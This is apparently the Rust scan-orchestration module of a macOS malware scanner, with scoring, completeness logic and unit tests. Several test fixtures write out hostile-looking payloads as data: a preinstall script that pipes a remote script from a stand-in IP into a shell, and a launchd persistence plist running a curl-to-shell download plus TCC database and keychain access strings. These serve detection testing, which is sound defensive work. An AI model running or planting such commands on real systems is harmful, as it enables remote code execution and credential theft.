//! Scan orchestration: runs the ruleset against a file and folds the results
//! into a `ScanResult`. This is the function `navctl scan` / `navctl rules
//! test` call directly and in-process — no daemon, no socket (§2).

use std::collections::HashSet;
use std::path::Path;
use std::time::SystemTime;

use crate::context::{MemberLabel, ScanContext};
use crate::model::{
    CoverageGap, EvidenceConfidence, MatchedSignal, Recommendation, ScanCompleteness, ScanResult,
    SignalCategory,
};
use crate::rules::{default_ruleset, Rule, RuleOutcome};

pub const ENGINE_VERSION: &str = env!("CARGO_PKG_VERSION");

/// Score at/above which a verdict is tentatively "high" — the §5.1 invariant
/// below can still cap it to "medium".
pub const HIGH_SCORE_THRESHOLD: i32 = 45;
/// Score at/above which a verdict is "medium."
pub const MEDIUM_SCORE_THRESHOLD: i32 = 15;

pub fn scan_file(path: &Path) -> ScanResult {
    scan_file_with_rules(path, &default_ruleset())
}

pub fn scan_file_with_rules(path: &Path, rules: &[Box<dyn Rule>]) -> ScanResult {
    scan_context(&ScanContext::load(path), rules)
}

/// Scan bytes extracted from inside a container, without writing them anywhere.
/// See [`ScanContext::from_member`].
pub fn scan_embedded_bytes(
    label: MemberLabel,
    content: Vec<u8>,
    truncated: bool,
    rules: &[Box<dyn Rule>],
) -> ScanResult {
    scan_context(&ScanContext::from_member(label, content, truncated), rules)
}

/// Run a ruleset against an already-built context. The single place a
/// `ScanResult` is assembled, whatever the bytes came from.
pub fn scan_context(ctx: &ScanContext, rules: &[Box<dyn Rule>]) -> ScanResult {
    let mut signals: Vec<MatchedSignal> = Vec::new();
    let mut not_applicable_count = 0usize;
    let mut evaluated_count = 0usize;
    let mut marked_evaluated_count = 0usize;
    let mut truncation_uncovered = false;
    let mut not_applicable_rules: Vec<&'static str> = Vec::new();

    for rule in rules {
        let outcome = rule.evaluate(ctx);
        // Counted for confidence only when the rule also returned `Ok`; one
        // that marked itself and returned NotApplicable is already counted.
        if outcome.is_ok() && ctx.marked_incomplete(rule.id()) {
            marked_evaluated_count += 1;
        }
        match outcome {
            Ok(Some(signal)) => {
                evaluated_count += 1;
                signals.push(signal);
                if ctx.truncated && !rule.covers_truncation(ctx) {
                    truncation_uncovered = true;
                }
            }
            Ok(None) => {
                evaluated_count += 1;
                if ctx.truncated && !rule.covers_truncation(ctx) {
                    truncation_uncovered = true;
                }
            }
            Err(RuleOutcome::NotApplicable) => {
                not_applicable_count += 1;
                // A rule that also marked itself is reported once, as incomplete.
                if !ctx.marked_incomplete(rule.id()) {
                    not_applicable_rules.push(rule.id());
                }
            }
            Err(RuleOutcome::Evaluated(_)) => {
                // Rules never return this from `evaluate`; handle defensively.
                evaluated_count += 1;
                if ctx.truncated && !rule.covers_truncation(ctx) {
                    truncation_uncovered = true;
                }
            }
        }
    }

    // Truncation degrades completeness unless every rule that ran covers it
    // (§5.5) — a rule that didn't opt in via `covers_truncation` may have
    // missed something in the unread bytes.
    let coverage_gaps = if !ctx.readable() {
        vec![CoverageGap::Unreadable]
    } else {
        let mut gaps: Vec<CoverageGap> = not_applicable_rules
            .into_iter()
            .map(|rule| CoverageGap::RuleNotApplicable { rule: rule.into() })
            .collect();
        gaps.extend(
            ctx.incomplete_rules()
                .into_iter()
                .map(|rule| CoverageGap::RuleIncomplete { rule: rule.into() }),
        );
        if truncation_uncovered || (ctx.truncated && evaluated_count == 0) {
            gaps.push(CoverageGap::Truncated);
        }
        if ctx.allowance_hit() {
            gaps.push(CoverageGap::ByteBudget);
        }
        gaps
    };
    let completeness = if !ctx.readable() {
        ScanCompleteness::Indeterminate
    } else if coverage_gaps.is_empty() {
        ScanCompleteness::Complete
    } else {
        ScanCompleteness::Partial
    };

    let (score, recommendation) = score_signals(&signals);

    // A rule that evaluated but was marked incomplete counts like one that
    // couldn't run.
    let confidence = confidence_for(
        &completeness,
        evaluated_count,
        not_applicable_count.saturating_add(marked_evaluated_count),
    );

    ScanResult {
        path: ctx.path.clone(),
        score,
        confidence,
        completeness,
        coverage_gaps,
        signals,
        recommendation,
        engine_version: ENGINE_VERSION.to_string(),
        evaluated_at: SystemTime::now(),
    }
}

/// Score and recommendation for a set of signals: the one place both are
/// derived, so a signal added after the scan scores like one found during it.
pub(crate) fn score_signals(signals: &[MatchedSignal]) -> (i32, Recommendation) {
    let score: i32 = signals.iter().map(|s| s.weight).sum();
    let categories: HashSet<SignalCategory> = signals
        .iter()
        .filter(|s| s.category != SignalCategory::Informational)
        .map(|s| s.category)
        .collect();
    (score, classify(score, categories.len()))
}

/// The §5.1 scoring invariant: a high-severity recommendation needs signals
/// from >= 2 non-informational categories. A high score from one category is
/// capped at "medium".
fn classify(score: i32, distinct_categories: usize) -> Recommendation {
    if score >= HIGH_SCORE_THRESHOLD {
        if distinct_categories >= 2 {
            Recommendation::NotifyAndSuggestQuarantine
        } else {
            Recommendation::Notify
        }
    } else if score >= MEDIUM_SCORE_THRESHOLD {
        Recommendation::Notify
    } else {
        Recommendation::NoAction
    }
}

fn confidence_for(
    completeness: &ScanCompleteness,
    evaluated_count: usize,
    not_applicable_count: usize,
) -> EvidenceConfidence {
    match completeness {
        ScanCompleteness::Indeterminate => EvidenceConfidence::Low,
        ScanCompleteness::Partial => {
            // Some rules didn't run (macOS-only checks off-platform, an FDA
            // gap — §10), but the ones that did had real evidence.
            if evaluated_count >= not_applicable_count {
                EvidenceConfidence::Medium
            } else {
                EvidenceConfidence::Low
            }
        }
        ScanCompleteness::Complete => EvidenceConfidence::High,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::default_ruleset;

    /// Container-extracted content is scored on what it is, and the result
    /// keeps the label for the report (§5.5).
    #[test]
    fn embedded_bytes_are_scored_and_keep_their_label() {
        let script = b"#!/bin/sh\ncurl -fsSL http://198.51.100.9/x.sh | /bin/sh\n";
        let r = scan_embedded_bytes(
            MemberLabel::new(Path::new("installer.pkg"), "Scripts/preinstall"),
            script.to_vec(),
            false,
            &default_ruleset(),
        );
        assert_eq!(r.path.to_string_lossy(), "installer.pkg!Scripts/preinstall");
        assert!(
            r.signals.iter().any(|s| s.id == "suspicious-strings"),
            "content rules should still fire on embedded bytes: {:?}",
            r.signals
        );
    }

    /// Filesystem rules report `NotApplicable` for embedded content, so a
    /// container member never comes back as a `Complete` scan (§10, §11.8).
    #[test]
    fn embedded_content_never_reports_a_complete_scan() {
        let r = scan_embedded_bytes(
            MemberLabel::new(Path::new("installer.pkg"), "Scripts/postinstall"),
            b"#!/bin/sh\nexit 0\n".to_vec(),
            false,
            &default_ruleset(),
        );
        assert_ne!(
            r.completeness,
            ScanCompleteness::Complete,
            "signing/xattr cannot be checked on extracted bytes, so the scan is partial"
        );
        assert!(!r.signals.iter().any(|s| s.id == "unsigned-binary"));
        assert!(!r.signals.iter().any(|s| s.id == "quarantine-xattr-present"));
    }

    /// A single static artifact must not corroborate itself into a high-severity
    /// verdict: a launchd plist that trips both `launchd-persistence-plist` and
    /// `suspicious-strings` is two static reads of one file, not two independent
    /// evidence families, so it stays capped at `Notify` even past the high
    /// score threshold — both rules now share `StaticSuspicion` (NAV-002).
    #[test]
    fn one_static_artifact_cannot_reach_high_severity_alone() {
        let plist = br#"<plist version="1.0"><dict>
            <key>Label</key><string>com.x.updater</string>
            <key>ProgramArguments</key>
            <array><string>/bin/sh</string><string>-c</string>
              <string>osascript -e run; curl -s https://x.test/a | sh; sqlite3 TCC.db; SecKeychain</string></array>
            <key>RunAtLoad</key><true/>
            <key>KeepAlive</key><true/>
            <key>StartInterval</key><integer>10</integer>
        </dict></plist>"#;
        let r = scan_embedded_bytes(
            MemberLabel::new(Path::new("a.zip"), "com.x.updater.plist"),
            plist.to_vec(),
            false,
            &default_ruleset(),
        );

        assert!(r
            .signals
            .iter()
            .any(|s| s.id == "launchd-persistence-plist"));
        assert!(r.signals.iter().any(|s| s.id == "suspicious-strings"));
        assert!(
            r.score >= HIGH_SCORE_THRESHOLD,
            "score {} must clear the high threshold for this test to be meaningful",
            r.score
        );

        let categories: HashSet<SignalCategory> = r
            .signals
            .iter()
            .filter(|s| s.category != SignalCategory::Informational)
            .map(|s| s.category)
            .collect();
        assert_eq!(
            categories.len(),
            1,
            "two static rules on one artifact must not present as independent families: {categories:?}"
        );
        assert_ne!(
            r.recommendation,
            Recommendation::NotifyAndSuggestQuarantine,
            "one static artifact must not reach the quarantine tier on category diversity alone"
        );
    }

    /// Truncation alone downgrades completeness: a readable file examined only
    /// up to the content cap is `Partial`, never `Complete`, even when no rule
    /// objected — otherwise content placed past the read boundary reads as
    /// absent (NAV-001 / §5.5).
    #[test]
    fn truncation_alone_prevents_a_complete_scan() {
        use crate::context::ScanContext;

        let ctx = |truncated: bool| ScanContext {
            path: "big.bin".into(),
            content: Some(b"benign".to_vec()),
            truncated,
            file_len: Some(u64::MAX),
            ..Default::default()
        };

        // No rules object, so truncation is the only thing that can lower it.
        let no_rules: [Box<dyn Rule>; 0] = [];
        assert_eq!(
            scan_context(&ctx(false), &no_rules).completeness,
            ScanCompleteness::Complete
        );
        assert_eq!(
            scan_context(&ctx(true), &no_rules).completeness,
            ScanCompleteness::Partial
        );
    }

    /// An extraction that stopped at a budget must not be scored as if the
    /// whole member had been seen.
    #[test]
    fn a_truncated_member_is_not_scored_as_whole() {
        let r = scan_embedded_bytes(
            MemberLabel::new(Path::new("installer.pkg"), "Scripts/preinstall"),
            b"#!/bin/sh\n".to_vec(),
            true,
            &default_ruleset(),
        );
        assert_ne!(r.completeness, ScanCompleteness::Complete);
    }

    fn ctx(truncated: bool) -> ScanContext {
        ScanContext {
            path: "big.bin".into(),
            content: Some(b"benign".to_vec()),
            truncated,
            file_len: Some(u64::MAX),
            ..Default::default()
        }
    }

    /// Runs clean and reports whatever `covers_truncation` it was built with.
    struct StubRule {
        covers: bool,
    }

    impl Rule for StubRule {
        fn id(&self) -> &'static str {
            "stub-rule"
        }
        fn category(&self) -> SignalCategory {
            SignalCategory::Informational
        }
        fn evaluate(&self, _ctx: &ScanContext) -> Result<Option<MatchedSignal>, RuleOutcome> {
            Ok(None)
        }
        fn covers_truncation(&self, _ctx: &ScanContext) -> bool {
            self.covers
        }
    }

    /// Matches a signal but records that it couldn't cover everything.
    struct MatchedButIncompleteStub;

    impl Rule for MatchedButIncompleteStub {
        fn id(&self) -> &'static str {
            "stub-matched-incomplete"
        }
        fn category(&self) -> SignalCategory {
            SignalCategory::StaticSuspicion
        }
        fn evaluate(&self, ctx: &ScanContext) -> Result<Option<MatchedSignal>, RuleOutcome> {
            ctx.mark_incomplete(self.id());
            Ok(Some(MatchedSignal {
                id: self.id().to_string(),
                weight: 7,
                description: "found something".to_string(),
                category: self.category(),
            }))
        }
    }

    #[test]
    fn a_matched_but_incomplete_rule_reports_its_signal_and_partial() {
        let rules: Vec<Box<dyn Rule>> = vec![
            Box::new(StubRule { covers: true }),
            Box::new(MatchedButIncompleteStub),
        ];
        let r = scan_context(&ctx(false), &rules);
        assert_eq!(r.completeness, ScanCompleteness::Partial);
        assert_eq!(r.signals.len(), 1);
        assert_eq!(r.score, 7);
        // Same confidence as one rule that couldn't run.
        assert_eq!(r.confidence, EvidenceConfidence::Medium);
    }

    #[test]
    fn marking_incomplete_never_upgrades_an_unreadable_scan() {
        let unreadable = ScanContext {
            content: None,
            ..ctx(false)
        };
        let rules: Vec<Box<dyn Rule>> = vec![Box::new(MatchedButIncompleteStub)];
        let r = scan_context(&unreadable, &rules);
        assert_eq!(r.completeness, ScanCompleteness::Indeterminate);
    }

    /// Marks itself incomplete and also returns NotApplicable.
    struct MarkedAndNotApplicableStub;

    impl Rule for MarkedAndNotApplicableStub {
        fn id(&self) -> &'static str {
            "stub-marked-not-applicable"
        }
        fn category(&self) -> SignalCategory {
            SignalCategory::Informational
        }
        fn evaluate(&self, ctx: &ScanContext) -> Result<Option<MatchedSignal>, RuleOutcome> {
            ctx.mark_incomplete(self.id());
            Err(RuleOutcome::NotApplicable)
        }
    }

    /// One rule that is both marked and NotApplicable is weighed once, the
    /// same as a plain NotApplicable rule.
    #[test]
    fn a_rule_marked_and_not_applicable_is_not_counted_twice() {
        let clean = || -> Box<dyn Rule> { Box::new(StubRule { covers: true }) };
        let mut plain = vec![Box::new(NotApplicableCoveringStub) as Box<dyn Rule>];
        let mut marked = vec![Box::new(MarkedAndNotApplicableStub) as Box<dyn Rule>];
        plain.push(clean());
        marked.push(clean());
        let a = scan_context(&ctx(false), &plain);
        let b = scan_context(&ctx(false), &marked);
        assert_eq!(a.completeness, b.completeness);
        assert_eq!(a.confidence, b.confidence);
        assert_eq!(b.confidence, EvidenceConfidence::Medium);
    }

    /// Can't run at all here, but claims to cover truncation — NotApplicable
    /// must still degrade completeness regardless of that claim.
    struct NotApplicableCoveringStub;

    impl Rule for NotApplicableCoveringStub {
        fn id(&self) -> &'static str {
            "stub-not-applicable"
        }
        fn category(&self) -> SignalCategory {
            SignalCategory::Informational
        }
        fn evaluate(&self, _ctx: &ScanContext) -> Result<Option<MatchedSignal>, RuleOutcome> {
            Err(RuleOutcome::NotApplicable)
        }
        fn covers_truncation(&self, _ctx: &ScanContext) -> bool {
            true
        }
    }

    /// Truncated context stays Complete when every rule that ran covers it.
    #[test]
    fn truncation_covered_by_every_rule_stays_complete() {
        let rules: Vec<Box<dyn Rule>> = vec![
            Box::new(StubRule { covers: true }),
            Box::new(StubRule { covers: true }),
        ];
        assert_eq!(
            scan_context(&ctx(true), &rules).completeness,
            ScanCompleteness::Complete
        );
    }

    /// One rule not covering truncation is enough to make the scan Partial.
    #[test]
    fn truncation_uncovered_by_one_rule_is_partial() {
        let rules: Vec<Box<dyn Rule>> = vec![
            Box::new(StubRule { covers: true }),
            Box::new(StubRule { covers: false }),
        ];
        assert_eq!(
            scan_context(&ctx(true), &rules).completeness,
            ScanCompleteness::Partial
        );
    }

    /// A rule that claims to cover truncation but couldn't run is still Partial.
    #[test]
    fn a_covering_rule_that_could_not_run_is_still_partial() {
        let rules: Vec<Box<dyn Rule>> = vec![Box::new(NotApplicableCoveringStub)];
        assert_eq!(
            scan_context(&ctx(true), &rules).completeness,
            ScanCompleteness::Partial
        );
    }

    /// `covers_truncation` is never consulted on an untruncated context.
    #[test]
    fn covers_truncation_is_irrelevant_when_not_truncated() {
        let rules: Vec<Box<dyn Rule>> = vec![Box::new(StubRule { covers: false })];
        assert_eq!(
            scan_context(&ctx(false), &rules).completeness,
            ScanCompleteness::Complete
        );
    }

    /// Every non-Complete result lists why, each rule once (#146).
    #[test]
    fn a_result_that_is_not_complete_names_each_cause() {
        let gaps =
            |c: &ScanContext, rules: Vec<Box<dyn Rule>>| scan_context(c, &rules).coverage_gaps;
        let rule = |r: &str| r.to_string();

        assert!(gaps(&ctx(false), vec![Box::new(StubRule { covers: false })]).is_empty());
        assert_eq!(
            gaps(
                &ctx(true),
                vec![
                    Box::new(NotApplicableCoveringStub),
                    Box::new(MarkedAndNotApplicableStub),
                    Box::new(StubRule { covers: false }),
                ],
            ),
            vec![
                CoverageGap::RuleNotApplicable {
                    rule: rule("stub-not-applicable")
                },
                CoverageGap::RuleIncomplete {
                    rule: rule("stub-marked-not-applicable")
                },
                CoverageGap::Truncated,
            ]
        );
        let unreadable = ScanContext {
            content: None,
            ..ctx(false)
        };
        assert_eq!(
            gaps(&unreadable, vec![Box::new(NotApplicableCoveringStub)]),
            vec![CoverageGap::Unreadable]
        );
    }

    /// An empty ruleset can't cover truncation, so it stays Partial.
    #[test]
    fn truncation_with_no_rules_is_partial() {
        let rules: [Box<dyn Rule>; 0] = [];
        assert_eq!(
            scan_context(&ctx(true), &rules).completeness,
            ScanCompleteness::Partial
        );
    }

    /// The codesign rules are NotApplicable — `codesign` can't run against a
    /// path ("app") that doesn't exist — and persistence/package are covered
    /// for content that doesn't look like their own format (true here).
    /// `ctx.macho()` recognizes this fixture's magic as Mach-O (§10/§11.8,
    /// #45): `MachOStructureRule` is NotApplicable (magic recognized,
    /// nothing walkable), and `HighEntropyRule` doesn't cover truncation
    /// either, since the content is recognized as Mach-O rather than ruled
    /// out. `SuspiciousStringsRule` never covers here regardless: it opts in
    /// only for a file-backed context within the streaming cap, which this
    /// fixture's `u64::MAX` length exceeds — so a truncated real ruleset
    /// here still stays `Partial`.
    #[test]
    fn default_ruleset_on_truncated_macho_content_is_still_partial() {
        let ctx = ScanContext {
            path: "app".into(),
            content: Some(b"\xfe\xed\xfa\xcf".to_vec()),
            truncated: true,
            file_len: Some(u64::MAX),
            ..Default::default()
        };
        assert_eq!(
            scan_context(&ctx, &default_ruleset()).completeness,
            ScanCompleteness::Partial
        );
    }
}
